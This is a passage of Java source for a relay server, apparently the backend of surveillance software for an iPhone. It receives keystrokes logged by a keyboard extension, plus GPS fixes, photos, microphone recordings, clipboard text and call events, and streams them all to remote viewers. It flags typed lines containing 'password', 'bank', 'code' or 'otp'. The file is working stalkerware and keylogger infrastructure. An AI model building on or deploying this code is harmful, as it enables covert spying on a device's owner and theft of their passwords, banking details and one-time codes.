package com.synci.app;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.URLDecoder;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collections;
import java.util.Deque;
import java.util.HashMap;
import java.util.HashSet;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.CopyOnWriteArrayList;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public final class RelayServer {
    public interface AssetSource {
        byte[] read(String path) throws IOException;
    }

    private final File clipsDir;
    private final AssetSource assets;
    private final int requestedPort;
    private final boolean harnessEnabled;
    private volatile long startedAtMs = 0;
    private static final int MAX_BODY_BYTES = MediaAssembler.MAX_BLOB_BYTES;
    private static final String DEVICE_LABEL = "iPhone";
    private final WireCrypto crypto = new WireCrypto(Protocol.DEVICE_TOKEN);
    private final WireCrypto mediaCrypto = new WireCrypto(Protocol.DEVICE_TOKEN);
    private final MediaAssembler mediaAssembler;
    private final java.util.concurrent.atomic.AtomicInteger ingestOversized = new java.util.concurrent.atomic.AtomicInteger();
    private String clipboardText = "";
    private ServerSocket server;
    private Thread acceptThread;
    private ExecutorService workers;
    private volatile boolean running;

    private final Object lock = new Object();
    private final Deque<String> diag = new ArrayDeque<>();
    private final JSONArray keys = new JSONArray();
    private final JSONArray keyIds = new JSONArray();
    private final JSONArray keyAts = new JSONArray();
    private final JSONArray keySessions = new JSONArray();
    private final Set<String> keySeen = new HashSet<>();
    private final Deque<String> keySeenOrder = new ArrayDeque<>();
    private final List<JSONObject> alerts = new ArrayList<>();
    private final List<JSONObject> clips = new ArrayList<>();
    private final List<JSONObject> mediaStored = new ArrayList<>();
    private final java.util.concurrent.atomic.AtomicInteger mediaRequests = new java.util.concurrent.atomic.AtomicInteger();
    private final java.util.concurrent.atomic.AtomicLong storedBytesTotal = new java.util.concurrent.atomic.AtomicLong();
    private final java.util.concurrent.atomic.AtomicLong packetsIn = new java.util.concurrent.atomic.AtomicLong();
    private final java.util.concurrent.atomic.AtomicLong packetsOut = new java.util.concurrent.atomic.AtomicLong();
    private final java.util.concurrent.atomic.AtomicLong reconnects = new java.util.concurrent.atomic.AtomicLong();
    private volatile boolean deviceEverConnected = false;
    private volatile Runnable stateListener;
    private volatile java.util.function.Consumer<String> uiEventSink;
    private final JSONObject health = new JSONObject();
    private final JSONObject mic = initialMic();
    private String photo;
    private JSONObject gps;
    private JSONObject boot;
    private boolean kbFull = false;
    private String kbHost = "";
    private long lastKeyAt = 0;
    private int keyCount = 0;
    private final List<String> keywords = new ArrayList<>(List.of("password", "bank", "code", "otp"));
    private final List<WsConn> viewers = new CopyOnWriteArrayList<>();
    private final List<MqttConn> mqttClients = new CopyOnWriteArrayList<>();
    private final Map<String, JSONObject> ackCache = new LinkedHashMap<String, JSONObject>(16, 0.75f, true) {
        @Override protected boolean removeEldestEntry(Map.Entry<String, JSONObject> eldest) { return size() > 256; }
    };
    private volatile WsConn deviceWs;
    private final Set<Socket> sockets = Collections.synchronizedSet(new HashSet<>());

    private static JSONObject initialMic() {
        try {
            return new JSONObject().put("on", JSONObject.NULL).put("engine", JSONObject.NULL).put("state", "unknown");
        } catch (Exception e) {
            return new JSONObject();
        }
    }

    public RelayServer(File clipsDir, int port, AssetSource assets) {
        this(clipsDir, port, assets, false);
    }

    public RelayServer(File clipsDir, int port, AssetSource assets, boolean harnessEnabled) {
        this.clipsDir = clipsDir;
        this.requestedPort = port;
        this.assets = assets;
        this.harnessEnabled = harnessEnabled;
        WireCrypto.setLogSink(line -> {
            try { addDiag(line); } catch (Exception ignored) {}
        });
        if (!clipsDir.exists()) clipsDir.mkdirs();
        this.mediaAssembler = new MediaAssembler(line -> {
            try { addDiag(line); } catch (Exception ignored) {}
        }, this::storeMedia);
    }

    private void storeMedia(MediaAssembler.StoredBlob blob) throws Exception {
        byte[] plain = mediaCrypto.openBlob(blob.sealed);
        if ("clip".equals(blob.kind)) {
            if (!isValidWav(plain)) throw new Exception("invalid wav");
            String name = safeClipName(blob.name.isEmpty() ? "clip-" + System.currentTimeMillis() + ".wav" : blob.name);
            if (name.isEmpty()) throw new Exception("bad clip name");
            File f = new File(clipsDir, name);
            try (FileOutputStream fos = new FileOutputStream(f)) { fos.write(plain); }
            JSONObject clip = new JSONObject();
            clip.put("type", "clip"); clip.put("name", name); clip.put("seconds", blob.seconds);
            clip.put("bytes", plain.length); clip.put("at", System.currentTimeMillis());
            clip.put("url", "/clips/" + name + "?t=" + Protocol.VIEWER_TOKEN);
            synchronized (lock) {
                clips.add(0, clip);
                while (clips.size() > 200) clips.remove(clips.size() - 1);
            }
            broadcast(clip);
        } else if ("photo".equals(blob.kind)) {
            if (!isValidJpeg(plain)) throw new Exception("invalid jpeg");
            String b64 = Base64.getEncoder().encodeToString(plain);
            synchronized (lock) { photo = b64; }
            JSONObject p = new JSONObject();
            p.put("type", "photo"); p.put("b64", b64);
            broadcast(p);
        } else {
            if (plain.length > MediaAssembler.MAX_BLOB_BYTES) throw new Exception("oversize");
            String name = safeClipName(blob.name.isEmpty() ? blob.blobId + ".bin" : blob.name);
            if (name.isEmpty()) name = blob.blobId + ".bin";
            File f = new File(clipsDir, name);
            try (FileOutputStream fos = new FileOutputStream(f)) { fos.write(plain); }
            JSONObject stored = new JSONObject();
            stored.put("type", "mediaStored"); stored.put("blobId", blob.blobId); stored.put("kind", blob.kind);
            stored.put("name", name); stored.put("bytes", plain.length);
            stored.put("sha256", blob.sha256); stored.put("at", System.currentTimeMillis());
            broadcast(stored);
        }
        JSONObject meta = new JSONObject();
        meta.put("blobId", blob.blobId); meta.put("kind", blob.kind); meta.put("name", blob.name);
        meta.put("seconds", blob.seconds); meta.put("sha256", blob.sha256);
        meta.put("bytes", blob.sealed.length); meta.put("total", (blob.sealed.length + MediaAssembler.MAX_CHUNK_BYTES - 1) / MediaAssembler.MAX_CHUNK_BYTES);
        synchronized (lock) {
            mediaStored.add(meta);
            while (mediaStored.size() > 200) mediaStored.remove(0);
        }
        storedBytesTotal.addAndGet(blob.sealed.length);
    }

    public boolean harnessEnabled() { return harnessEnabled; }

    public byte[] harnessAsset(String path) throws IOException {
        if (assets != null) return assets.read(path);
        File f = new File(path);
        if (f.isFile()) return java.nio.file.Files.readAllBytes(f.toPath());
        throw new IOException("asset not found: " + path);
    }

    public long storedBytesTotal() { return storedBytesTotal.get(); }

    public long uptimeSeconds() {
        if (startedAtMs == 0) return 0;
        return Math.max(0, (System.currentTimeMillis() - startedAtMs) / 1000L);
    }

    private long clipsBytes() {
        long total = 0;
        File[] fs = clipsDir.listFiles();
        if (fs != null) for (File f : fs) if (f.isFile()) total += f.length();
        return total;
    }

    public int queueDepth() { return mediaAssembler.inFlightBlobs(); }

    public boolean deviceConnected() { return deviceWs != null || !mqttClients.isEmpty(); }

    public String statusText() { return "relay: " + (deviceConnected() ? "up" : "down") + " · " + queueDepth() + " queued"; }

    public void setStateListener(Runnable listener) { this.stateListener = listener; }

    // setUiEventSink installs the local dashboard event forwarder.
    public void setUiEventSink(java.util.function.Consumer<String> s) { uiEventSink = s; }

    private void emitToLocalUi(JSONObject m) {
        java.util.function.Consumer<String> s = uiEventSink;
        if (s != null) { try { s.accept(m.toString()); } catch (Exception ignored) {} }
    }

    private void notifyState() { Runnable r = stateListener; if (r != null) r.run(); }

    private void noteDeviceConnected() {
        if (deviceEverConnected) reconnects.incrementAndGet(); else deviceEverConnected = true;
    }

    public JSONObject uiState() throws Exception {
        JSONObject o = new JSONObject();
        boolean conn = deviceConnected();
        o.put("connected", conn);
        o.put("status", conn ? "up" : "down");
        o.put("devices", connectedDevices());
        o.put("uptime", uptimeSeconds());
        o.put("relayUptimeSeconds", uptimeSeconds());
        o.put("queueDepth", queueDepth());
        o.put("packetsIn", packetsIn.get());
        o.put("packetsOut", packetsOut.get());
        o.put("reconnects", reconnects.get());
        o.put("counters", new JSONObject().put("packetsIn", packetsIn.get())
                .put("packetsOut", packetsOut.get()).put("reconnects", reconnects.get()));
        o.put("history", snapshot());
        o.put("health", healthJson());
        return o;
    }

    public void logUptime() throws Exception {
        addDiag("relay uptime=" + uptimeSeconds() + "s");
    }

    public int port() {
        return server == null ? -1 : server.getLocalPort();
    }

    public void start() throws IOException {
        server = new ServerSocket();
        server.setReuseAddress(true);
        server.bind(new InetSocketAddress(requestedPort));
        startedAtMs = System.currentTimeMillis();
        running = true;
        workers = Executors.newCachedThreadPool();
        acceptThread = new Thread(() -> {
            while (running) {
                try {
                    Socket s = server.accept();
                    sockets.add(s);
                    workers.execute(() -> serve(s));
                } catch (IOException e) {
                    if (running) break;
                }
            }
        }, "sync2-relay-accept");
        acceptThread.setDaemon(true);
        acceptThread.start();
    }

    public void stop() {
        running = false;
        try { if (server != null) server.close(); } catch (Exception ignored) {}
        synchronized (sockets) {
            for (Socket s : new ArrayList<>(sockets)) { try { s.close(); } catch (Exception ignored) {} }
            sockets.clear();
        }
        if (workers != null) workers.shutdownNow();
    }

    // ---- state helpers ----

    private JSONObject snapshot() throws Exception {
        synchronized (lock) {
            JSONObject o = new JSONObject();
            o.put("type", "snapshot");
            o.put("connected", deviceConnected());
            JSONArray devices = connectedDevices();
            o.put("devices", devices);
            if (devices.length() > 0) o.put("dev", DEVICE_LABEL);
            o.put("keys", keys);
            o.put("keyIds", keyIds);
            o.put("keyAts", keyAts);
            o.put("keySessions", keySessions);
            JSONArray a = new JSONArray();
            for (JSONObject x : alerts) a.put(x);
            o.put("alerts", a);
            JSONArray c = new JSONArray();
            for (JSONObject x : clips) c.put(x);
            o.put("clips", c);
            if (photo != null) o.put("photo", photo);
            if (gps != null) o.put("gps", gps);
            if (boot != null) o.put("boot", boot);
            o.put("health", health);
            o.put("mic", mic);
            o.put("keylog", keylogHealth());
            return o;
        }
    }

    private JSONObject keylogHealth() throws Exception {
        JSONObject o = new JSONObject();
        long age = lastKeyAt > 0 ? Math.max(0, (System.currentTimeMillis() - lastKeyAt) / 1000) : -1;
        String state;
        if (lastKeyAt == 0) state = "never seen";
        else if (age > 86400) state = "keyboard not selected";
        else if (!kbFull) state = "full access off";
        else if (keyCount == 0) state = "no keys";
        else state = "ok";
        o.put("state", state);
        o.put("keys", keyCount);
        o.put("full", kbFull);
        o.put("seenAge", age);
        o.put("host", kbHost);
        return o;
    }

    public JSONObject healthJson() throws Exception {
        synchronized (lock) {
            JSONObject o = new JSONObject();
            o.put("ok", true);
            o.put("diag", diag.size());
            o.put("keys", keys.length());
            o.put("alerts", alerts.size());
            o.put("clips", clips.size());
            o.put("ingestOversized", ingestOversized.get());
            o.put("media", new JSONObject()
                    .put("oversize", mediaAssembler.oversizeCount())
                    .put("corrupt", mediaAssembler.corruptCount())
                    .put("ingestEvents", mediaAssembler.ingestEvents())
                    .put("requests", mediaRequests.get()));
            o.put("clipboard", clipboardText);
            o.put("device", deviceConnected());
            o.put("devices", connectedDevices());
            o.put("viewers", viewers.size());
            o.put("clipsBytes", clipsBytes());
            o.put("up", startedAtMs == 0 ? "0" : String.valueOf(startedAtMs));
            o.put("uptime", uptimeSeconds());
            o.put("uptimeSec", uptimeSeconds());
            o.put("relayUptime", uptimeSeconds());
            o.put("relayUptimeSeconds", uptimeSeconds());
            o.put("reconnects", reconnects.get());
            o.put("packetsIn", packetsIn.get());
            o.put("packetsOut", packetsOut.get());
            o.put("queueDepth", queueDepth());
            o.put("mic", mic);
            o.put("health", health);
            o.put("keylog", keylogHealth());
            if (harnessEnabled) {
                o.put("version", "2.0");
                o.put("chunkMax", MediaAssembler.MAX_CHUNK_BYTES);
                o.put("jpegCap", 200 * 1024);
                o.put("wavCap", 60);
                o.put("blobsInFlight", mediaAssembler.inFlightBlobs());
                o.put("retriesTotal", mediaAssembler.duplicateChunks());
                o.put("corruptionsTotal", mediaAssembler.corruptCount());
                o.put("storedBytes", storedBytesTotal.get());
            }
            return o;
        }
    }

    private JSONArray connectedDevices() {
        JSONArray a = new JSONArray();
        if (deviceConnected()) a.put(DEVICE_LABEL);
        return a;
    }

    private void broadcast(JSONObject m) {
        try { if (!m.has("dev")) m.put("dev", DEVICE_LABEL); } catch (Exception ignored) {}
        String s = m.toString();
        for (WsConn c : viewers) {
            try { c.sendText(s); } catch (Exception e) { viewers.remove(c); }
        }
    }

    public void logDiag(String line) { try { addDiag(line); } catch (Exception ignored) {} }

    private void addDiag(String line) throws Exception {
        if (line == null) return;
        String trimmed = line.length() > 1000 ? line.substring(0, 1000) : line;
        synchronized (lock) {
            diag.addFirst(trimmed);
            while (diag.size() > 200) diag.removeLast();
            java.util.regex.Matcher mm = java.util.regex.Pattern.compile("\\bmic on=(0|1) engine=(0|1) state=(\\w+)").matcher(trimmed);
            if (mm.find()) {
                try {
                    mic.put("on", "1".equals(mm.group(1)));
                    mic.put("engine", "1".equals(mm.group(2)));
                    mic.put("state", mm.group(3));
                } catch (Exception ignored) {}
            }
            java.util.regex.Matcher kb = java.util.regex.Pattern.compile("\\bkb up\\b.*\\bfull=(true|false|1|0)").matcher(trimmed);
            if (kb.find()) kbFull = "true".equalsIgnoreCase(kb.group(1)) || "1".equals(kb.group(1));
            java.util.regex.Matcher host = java.util.regex.Pattern.compile("\\bhost=([^\\s]+)").matcher(trimmed);
            if (host.find()) kbHost = host.group(1);
            if (trimmed.contains("kb up")) lastKeyAt = System.currentTimeMillis();
        }
    }

    private void addAlert(JSONObject a) throws Exception {
        synchronized (lock) {
            alerts.add(0, a);
            while (alerts.size() > 200) alerts.remove(alerts.size() - 1);
            String f = a.optString("feature", "");
            if (!f.isEmpty()) health.put(f, a.optBoolean("ok", true) ? "" : a.optString("reason", ""));
        }
        broadcast(a);
    }

    private boolean isValidJpeg(byte[] b) {
        return b != null && b.length >= 5 && (b[0] & 0xff) == 0xff && (b[1] & 0xff) == 0xd8
                && (b[b.length - 2] & 0xff) == 0xff && (b[b.length - 1] & 0xff) == 0xd9;
    }

    private boolean isValidWav(byte[] b) {
        if (b == null || b.length <= 44) return false;
        if (b[0] != 'R' || b[1] != 'I' || b[2] != 'F' || b[3] != 'F') return false;
        if (b[8] != 'W' || b[9] != 'A' || b[10] != 'V' || b[11] != 'E') return false;
        int off = 12;
        boolean fmt = false;
        while (off + 8 <= b.length) {
            String id = new String(b, off, 4, StandardCharsets.US_ASCII);
            long len = (b[off + 4] & 0xffL) | ((b[off + 5] & 0xffL) << 8) | ((b[off + 6] & 0xffL) << 16) | ((b[off + 7] & 0xffL) << 24);
            off += 8;
            if (len < 0 || off + len > b.length) return false;
            if (id.equals("fmt ")) { if (len < 16) return false; fmt = true; }
            if (id.equals("data")) return fmt && len > 0 && off + len <= b.length;
            off += (int) len + ((int) len & 1);
        }
        return false;
    }

    private void processDeviceMessage(JSONObject m) throws Exception {
        if (!m.has("dev")) m.put("dev", DEVICE_LABEL);
        String type = m.optString("type", "");
        switch (type) {
            case "loc": {
                synchronized (lock) { gps = m; }
                broadcast(m);
                emitToLocalUi(m);
                break;
            }
            case "key": {
                JSONArray lines = m.optJSONArray("lines");
                JSONArray ids = m.optJSONArray("lineIds");
                JSONArray ats = m.optJSONArray("ats");
                JSONArray sessions = m.optJSONArray("sessions");
                if (lines != null) {
                    int n = Math.min(lines.length(), 500);
                    List<JSONObject> keywordAlerts = new ArrayList<>();
                    synchronized (lock) {
                        for (int i = 0; i < n; i++) {
                            String text = lines.optString(i, "");
                            String id = ids != null ? ids.optString(i, "") : "";
                            if (!id.isEmpty()) {
                                if (!keySeen.add(id)) continue;
                                keySeenOrder.addLast(id);
                                while (keySeenOrder.size() > 20000) keySeen.remove(keySeenOrder.removeFirst());
                            }
                            keys.put(text);
                            keyIds.put(id.isEmpty() ? ("h-" + (keyCount + i)) : id);
                            keyAts.put(ats != null ? ats.optLong(i, System.currentTimeMillis()) : System.currentTimeMillis());
                            keySessions.put(sessions != null ? sessions.optString(i, "") : "");
                            if (keys.length() > 2000) {
                                keys.remove(0); keyIds.remove(0); keyAts.remove(0); keySessions.remove(0);
                            }
                            keyCount++;
                            lastKeyAt = System.currentTimeMillis();
                            for (String kw : keywords) {
                                if (!kw.isEmpty() && text.toLowerCase(Locale.US).contains(kw.toLowerCase(Locale.US))) {
                                    JSONObject a = new JSONObject();
                                    a.put("type", "alert"); a.put("title", "Keyword: " + kw); a.put("reason", text);
                                    a.put("feature", "keywordTriggers"); a.put("ok", true); a.put("at", System.currentTimeMillis() / 1000);
                                    keywordAlerts.add(a);
                                }
                            }
                        }
                        if (n > 0) kbFull = kbFull || true;
                    }
                    broadcast(m);
                    for (JSONObject a : keywordAlerts) addAlert(a);
                }
                break;
            }
            case "photo": {
                String b64 = m.optString("b64", "");
                byte[] raw;
                try { raw = Base64.getDecoder().decode(b64); } catch (Exception e) { raw = new byte[0]; }
                if (!isValidJpeg(raw)) {
                    JSONObject err = new JSONObject();
                    err.put("type", "media-error"); err.put("media", "photo"); err.put("reason", "invalid or empty JPEG");
                    broadcast(err);
                    return;
                }
                synchronized (lock) { photo = b64; }
                broadcast(m);
                break;
            }
            case "alert": {
                addAlert(m);
                break;
            }
            case "diag": {
                addDiag(m.optString("line", ""));
                broadcast(m);
                break;
            }
            case "boot": {
                synchronized (lock) { boot = m; }
                broadcast(m);
                break;
            }
            case "clipboard": {
                synchronized (lock) { clipboardText = m.optString("text", ""); }
                broadcast(m);
                break;
            }
            case "mic": case "session": {
                if ("mic".equals(type)) {
                    synchronized (lock) {
                        if (m.has("on")) mic.put("on", m.optBoolean("on", false));
                        if (m.has("engine")) mic.put("engine", m.optBoolean("engine", false));
                        if (m.has("state")) mic.put("state", m.optString("state", "unknown"));
                        if (m.has("started")) mic.put("started", m.optDouble("started", 0));
                    }
                }
                broadcast(m);
                break;
            }
            case "call": case "battery": case "power": case "motion": case "photoLoc": case "pcm": case "clip": {
                broadcast(m);
                emitToLocalUi(m);
                break;
            }
            default:
                break;
        }
    }

    private JSONObject ackFor(JSONObject m) throws Exception {
        String id = m.optString("id", "");
        if (id.isEmpty()) return null;
        JSONObject ack = new JSONObject();
        ack.put("type", "ack");
        ack.put("id", id);
        return ack;
    }

    private void sendAckFor(JSONObject m, RawReply reply) throws Exception {
        if (reply == null) return;
        String id = m.optString("id", "");
        JSONObject ack = null;
        if (!id.isEmpty()) {
            synchronized (ackCache) { ack = ackCache.get(id); }
        }
        if (ack == null) {
            ack = ackFor(m);
            if (ack == null) return;
            if (!id.isEmpty()) {
                synchronized (ackCache) { ackCache.put(id, ack); }
            }
        }
        byte[] sealed = crypto.sealMessage(ack, 1);
        reply.send(sealed);
        packetsOut.incrementAndGet();
    }

    private void processRawDevice(byte[] frame, RawReply reply) {
        packetsIn.incrementAndGet();
        try {
            WireCrypto.OpenedMessage opened = crypto.openMessageDetailed(frame, 0);
            if (!opened.duplicate) {
                processDeviceMessage(opened.object);
                crypto.commitId(opened.object.optString("id", ""));
                notifyState();
            }
            try { sendAckFor(opened.object, reply); } catch (Exception ignored) {}
            return;
        } catch (Exception sealedFailure) {
            // Fall through: chunked-media control envelopes are plaintext JSON
            // because the whole blob ciphertext (not each chunk) is sealed and
            // the blob counter advances once per blob.
        }
        try {
            JSONObject m = new JSONObject(new String(frame, StandardCharsets.UTF_8));
            if (!"media".equals(m.optString("type"))) return;
            JSONObject ack = handleMedia(m);
            if (ack != null && reply != null) { reply.send(ack.toString().getBytes(StandardCharsets.UTF_8)); packetsOut.incrementAndGet(); }
            notifyState();
        } catch (Exception ignored) {}
    }

    private JSONObject handleMedia(JSONObject m) throws Exception {
        String action = m.optString("action", "chunk");
        String blobId = m.optString("blobId", "");
        MediaAssembler.Ack a;
        if ("sync".equals(action)) {
            a = mediaAssembler.sync(blobId, m.optInt("total", 0), m.optString("sha256", ""));
        } else {
            a = mediaAssembler.accept(blobId, m.optInt("total", 0), m.optInt("seq", -1),
                    m.optString("sha256", ""), m.optString("chunkSha256", ""),
                    m.optString("kind", "file"), m.optString("name", ""),
                    m.optDouble("seconds", 0), m.optString("b64", ""));
        }
        JSONObject o = new JSONObject();
        o.put("type", "mediaAck");
        o.put("blobId", a.blobId);
        if (a.sync) o.put("sync", true); else o.put("seq", a.seq);
        o.put("ok", a.ok);
        if (a.reason != null && !a.reason.isEmpty()) o.put("reason", a.reason);
        if (a.complete) o.put("complete", true);
        if (a.duplicate) o.put("duplicate", true);
        JSONArray have = new JSONArray();
        for (int v : a.have) have.put(v);
        o.put("have", have);
        return o;
    }

    private interface RawReply {
        void send(byte[] frame);
    }

    // ---- HTTP ----

    private void serve(Socket socket) {
        try (Socket s = socket) {
            s.setSoTimeout(0);
            BufferedInputStream in = new BufferedInputStream(s.getInputStream());
            OutputStream out = s.getOutputStream();
            String requestLine = readLine(in);
            if (requestLine == null || requestLine.isEmpty()) return;
            String[] parts = requestLine.split(" ");
            if (parts.length < 2) return;
            String method = parts[0];
            String target = parts[1];
            Map<String, String> headers = new HashMap<>();
            String line;
            while ((line = readLine(in)) != null && !line.isEmpty()) {
                int idx = line.indexOf(':');
                if (idx > 0) headers.put(line.substring(0, idx).trim().toLowerCase(Locale.US), line.substring(idx + 1).trim());
            }
            int q = target.indexOf('?');
            String path = q >= 0 ? target.substring(0, q) : target;
            Map<String, String> query = parseQuery(q >= 0 ? target.substring(q + 1) : "");
            String auth = headers.getOrDefault("authorization", "");
            String bearer = auth.regionMatches(true, 0, "Bearer ", 0, 7) ? auth.substring(7).trim() : "";
            String token = !bearer.isEmpty() ? bearer : first(query, "t", "token");

            if (path.equals(Protocol.WS_PATH) || path.equals(Protocol.MQTT_PATH)) {
                if (token == null || !isAnyToken(token)) {
                    sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8));
                    return;
                }
                String wsKey = headers.get("sec-websocket-key");
                if (wsKey == null) { sendHttp(out, 400, "application/json", "{\"error\":\"bad ws\"}".getBytes(StandardCharsets.UTF_8)); return; }
                String accept = Base64.getEncoder().encodeToString(MessageDigest.getInstance("SHA-1")
                        .digest((wsKey + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").getBytes(StandardCharsets.US_ASCII)));
                String resp = "HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: " + accept + "\r\n\r\n";
                out.write(resp.getBytes(StandardCharsets.US_ASCII));
                out.flush();
                WsConn conn = new WsConn(s, in, out);
                if (path.equals(Protocol.WS_PATH)) serveWs(conn, token);
                else serveMqtt(conn, token);
                return;
            }

            int len = parseInt(headers.get("content-length"), 0);
            if (len > MAX_BODY_BYTES) {
                int c = ingestOversized.incrementAndGet();
                try { addDiag("ingest oversize http bytes=" + len + " max=" + MAX_BODY_BYTES + " count=" + c); } catch (Exception ignored) {}
                sendHttp(out, 413, "application/json", "{\"error\":\"too large\"}".getBytes(StandardCharsets.UTF_8));
                return;
            }
            byte[] body = new byte[Math.max(0, len)];
            int off = 0;
            while (off < body.length) {
                int r = in.read(body, off, body.length - off);
                if (r < 0) break;
                off += r;
            }
            if (off != body.length) body = java.util.Arrays.copyOf(body, off);

            if (path.equals("/run")) {
                if (!harnessEnabled) { sendHttp(out, 404, "application/json", "{\"error\":\"not found\"}".getBytes(StandardCharsets.UTF_8)); return; }
                if (!method.equalsIgnoreCase("POST") || !isAnyToken(token)) { sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8)); return; }
                String caseName = "";
                long seed = 1;
                try {
                    JSONObject req = new JSONObject(new String(body, StandardCharsets.UTF_8));
                    caseName = req.optString("case", req.optString("name", ""));
                    seed = req.optLong("seed", 1);
                } catch (Exception ignored) {}
                JSONObject result;
                try {
                    result = DeviceHarness.run(this, caseName, seed);
                } catch (Throwable t) {
                    result = new JSONObject();
                    result.put("case", caseName); result.put("passed", false); result.put("ok", false);
                    result.put("chunks", 0); result.put("retried", new JSONArray()); result.put("retriedIndices", new JSONArray());
                    result.put("detail", String.valueOf(t));
                }
                sendHttp(out, 200, "application/json", result.toString().getBytes(StandardCharsets.UTF_8));
            } else if (path.equals("/media")) {
                if (!method.equalsIgnoreCase("POST") || !tokenEq(token, Protocol.DEVICE_TOKEN)) {
                    sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8)); return;
                }
                mediaRequests.incrementAndGet();
                try {
                    JSONObject m = new JSONObject(new String(body, StandardCharsets.UTF_8));
                    if (!"media".equals(m.optString("type"))) {
                        sendHttp(out, 400, "application/json", "{\"error\":\"media required\"}".getBytes(StandardCharsets.UTF_8)); return;
                    }
                    JSONObject ack = handleMedia(m);
                    notifyState();
                    sendHttp(out, 200, "application/json", ack.toString().getBytes(StandardCharsets.UTF_8));
                } catch (Exception e) {
                    sendHttp(out, 400, "application/json", "{\"error\":\"bad media json\"}".getBytes(StandardCharsets.UTF_8));
                }
            } else if (path.equals("/media/stored")) {
                if (!isAnyToken(token)) { sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8)); return; }
                JSONArray arr = new JSONArray();
                JSONArray diagArr = new JSONArray();
                synchronized (lock) {
                    for (JSONObject x : mediaStored) arr.put(x);
                    for (String l : diag) diagArr.put(l);
                }
                JSONObject o = new JSONObject();
                o.put("stored", arr);
                o.put("media", new JSONObject()
                        .put("oversize", mediaAssembler.oversizeCount())
                        .put("corrupt", mediaAssembler.corruptCount())
                        .put("ingestEvents", mediaAssembler.ingestEvents())
                        .put("requests", mediaRequests.get()));
                o.put("diag", diagArr);
                sendHttp(out, 200, "application/json", o.toString().getBytes(StandardCharsets.UTF_8));
            } else if (path.equals("/health")) {
                if (!isAnyToken(token)) { sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8)); return; }
                sendHttp(out, 200, "application/json", healthJson().toString().getBytes(StandardCharsets.UTF_8));
            } else if (path.equals("/diag")) {
                if (method.equalsIgnoreCase("GET")) {
                    JSONArray arr = new JSONArray();
                    synchronized (lock) { for (String l : diag) arr.put(l); }
                    JSONObject o = new JSONObject().put("lines", arr);
                    sendHttp(out, 200, "application/json", o.toString().getBytes(StandardCharsets.UTF_8));
                } else if (method.equalsIgnoreCase("POST")) {
                    if (!tokenEq(token, Protocol.DEVICE_TOKEN)) { sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8)); return; }
                    try {
                        JSONObject o = new JSONObject(new String(body, StandardCharsets.UTF_8));
                        String diagLine = o.optString("line", "");
                        if (diagLine.isEmpty()) { sendHttp(out, 400, "application/json", "{\"error\":\"line\"}".getBytes(StandardCharsets.UTF_8)); return; }
                        addDiag(diagLine);
                        broadcast(new JSONObject().put("type", "diag").put("line", diagLine));
                        sendHttp(out, 200, "application/json", "{\"ok\":true}".getBytes(StandardCharsets.UTF_8));
                    } catch (Exception e) { sendHttp(out, 400, "application/json", "{\"error\":\"bad json\"}".getBytes(StandardCharsets.UTF_8)); }
                } else sendHttp(out, 405, "application/json", "{\"error\":\"method\"}".getBytes(StandardCharsets.UTF_8));
            } else if (path.equals("/keys")) {
                if (method.equalsIgnoreCase("GET")) {
                    if (!isAnyToken(token)) { sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8)); return; }
                    synchronized (lock) { sendHttp(out, 200, "application/json", keys.toString().getBytes(StandardCharsets.UTF_8)); }
                } else if (method.equalsIgnoreCase("POST")) {
                    if (!tokenEq(token, Protocol.DEVICE_TOKEN)) { sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8)); return; }
                    try {
                        JSONObject o = new JSONObject(new String(body, StandardCharsets.UTF_8));
                        JSONArray lines = o.optJSONArray("lines");
                        if (lines == null || lines.length() == 0) { sendHttp(out, 204, "application/json", new byte[0]); return; }
                        o.put("type", "key");
                        processDeviceMessage(o);
                        synchronized (lock) { kbFull = true; lastKeyAt = System.currentTimeMillis(); }
                        sendHttp(out, 200, "application/json", "{\"ok\":true}".getBytes(StandardCharsets.UTF_8));
                    } catch (Exception e) { sendHttp(out, 400, "application/json", "{\"error\":\"bad json\"}".getBytes(StandardCharsets.UTF_8)); }
                } else sendHttp(out, 405, "application/json", "{\"error\":\"method\"}".getBytes(StandardCharsets.UTF_8));
            } else if (path.equals("/upload")) {
                if (!method.equalsIgnoreCase("POST") || !tokenEq(token, Protocol.DEVICE_TOKEN)) {
                    sendHttp(out, 403, "application/json", "{\"error\":\"forbidden\"}".getBytes(StandardCharsets.UTF_8)); return;
                }
                try {
                    byte[] wav = crypto.openClip(body);
                    if (!isValidWav(wav)) { sendHttp(out, 400, "application/json", "{\"error\":\"invalid wav\"}".getBytes(StandardCharsets.UTF_8)); return; }
                    String rawName = first(query, "name");
                    String name = safeClipName(rawName == null ? "clip-" + System.currentTimeMillis() + ".wav" : rawName);
                    if (name.isEmpty()) { sendHttp(out, 400, "application/json", "{\"error\":\"bad name\"}".getBytes(StandardCharsets.UTF_8)); return; }
                    File clipFile = new File(clipsDir, name);
                    try (FileOutputStream fos = new FileOutputStream(clipFile)) { fos.write(wav); }
                    JSONObject clip = new JSONObject();
                    clip.put("type", "clip"); clip.put("name", name);
                    clip.put("seconds", Double.parseDouble(first(query, "seconds") == null ? "0" : first(query, "seconds")));
                    clip.put("bytes", wav.length); clip.put("at", System.currentTimeMillis());
